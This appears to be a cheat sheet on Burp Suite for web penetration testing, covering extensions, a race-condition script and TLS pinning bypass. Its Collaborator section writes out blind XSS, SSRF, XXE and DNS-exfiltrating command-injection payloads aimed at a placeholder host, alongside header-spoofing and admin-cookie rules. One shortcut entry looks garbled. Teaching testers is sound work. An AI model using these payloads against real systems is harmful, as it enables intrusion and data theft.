# 🔬 Burp Suite Tips & Tricks

## Overview

Burp Suite is the essential tool for web application penetration testing. This page covers power-user tips, useful extensions, and key workflows.

---

## Essential Settings

```
# Intercept on/off shortcut: Ctrl+T (or click toggle)
# Open repeater: Ctrl+R (from Proxy or Scanner)
# Search in response: Ctrl+F in Repeater
# Comment request: Right-click → "Add comment"
# Highlight request: Right-click → "Highlight"
```

---

## Must-Have Extensions (BApp Store)

```
# Install via: Extender → BApp Store

Essential:
- HTTP Request Smuggler      → detect desync attacks
- InQL                       → GraphQL analysis
- JWT Editor                 → JWT attack toolkit
- Autorize                   → auto authorization testing (IDOR)
- Param Miner                → find hidden parameters
- Active Scan++              → enhanced active scanning
- Turbo Intruder             → high-speed fuzzing (race conditions)

Useful:
- Upload Scanner             → test file upload bypasses
- Logger++                   → advanced request logging with filters
- GAP – Get All Parameters   → extract all params from site
- JS Beautifier              → prettify minified JS
- Retire.js                  → find vulnerable JS libraries
- Software Vulnerability Scanner → CVE detection
```

---

## Match & Replace Rules (Proxy Settings)

```
# Auto-add security bypass header to all requests:
Type: Request header
Match: (blank)
Replace: X-Forwarded-For: 127.0.0.1

# Auto-change User-Agent
Type: Request header
Match: User-Agent: .*
Replace: User-Agent: Googlebot/2.1

# Auto-set admin cookie
Type: Request header
Match: Cookie:
Replace: Cookie: role=admin; session=YOUR_TOKEN
```

---

## Turbo Intruder (Race Conditions)

```python
# Send 50 identical requests simultaneously
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=50,
                           requestsPerConnection=1,
                           pipeline=False)
    for i in range(50):
        engine.queue(target.req)

def handleResponse(req, interesting):
    table.add(req)
```

---

## Burp Collaborator Workflow

```
1. Go to: Burp → Burp Collaborator client
2. Click "Copy to clipboard" to get your collaborator URL
3. Use in:
   - SSRF payloads: http://YOUR_COLLAB_URL/
   - Blind XSS: <script src="//YOUR_COLLAB_URL/"></script>
   - Blind command injection: nslookup `id`.YOUR_COLLAB_URL
   - XXE: <!ENTITY xxe SYSTEM "http://YOUR_COLLAB_URL/">
4. Click "Poll now" to check for interactions
```

---

## Scanning Best Practices

```
# Target → right-click → "Actively scan this host"
# Or: Proxy → right-click on request → "Send to Scanner"

# Configure scan for less noise:
# Scanner → Scan optimization → Minimize false positives

# Focus scanner on specific paths:
# Scanner → Scan → Custom scope
```

---

## Intruder Attack Types

| Type | Use Case |
|---|---|
| Sniper | Test one parameter with a list |
| Battering Ram | Use same payload in all positions simultaneously |
| Pitchfork | Use different lists for each position in parallel |
| Cluster Bomb | All combinations of multiple lists (cartesian product) |

---

## Useful Shortcuts

| Shortcut | Action |
|---|---|
| Ctrl+R | Send to Repeater |
| Ctrl+I | Send to Intruder |
| Ctrl+T | Toggle Intercept |
| Ctrl+Shift+U | URL decode selection |
| Ctrl+Shift+E | HTML encode selection |
| Ctrl+Shift+B | Base64 encode selection |
| Ctrl+Shift+Maj | URL encode selection |
| F12 | Open Decoder tab |

---

## Bypassing TLS Pinning (Mobile Apps)

```
1. Install Burp CA certificate on device
2. For pinned apps, use:
   - Frida + SSL Kill Switch 2 (iOS)
   - Frida + TrustMeAlready (Android)
   - objection: `objection --gadget "App" explore` → `android sslpinning disable`
```

---

## Project Saving & Notes

```
# Save project with all history:
File → Save project

# Add notes to request in Repeater:
# Right-click → "Add issue note"

# Color-code in Proxy history:
# Right-click → Highlight → Red/Orange/Yellow
```

---

## References

- [PortSwigger Web Academy (free labs)](https://portswigger.net/web-security)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [BApp Store](https://portswigger.net/bappstore)
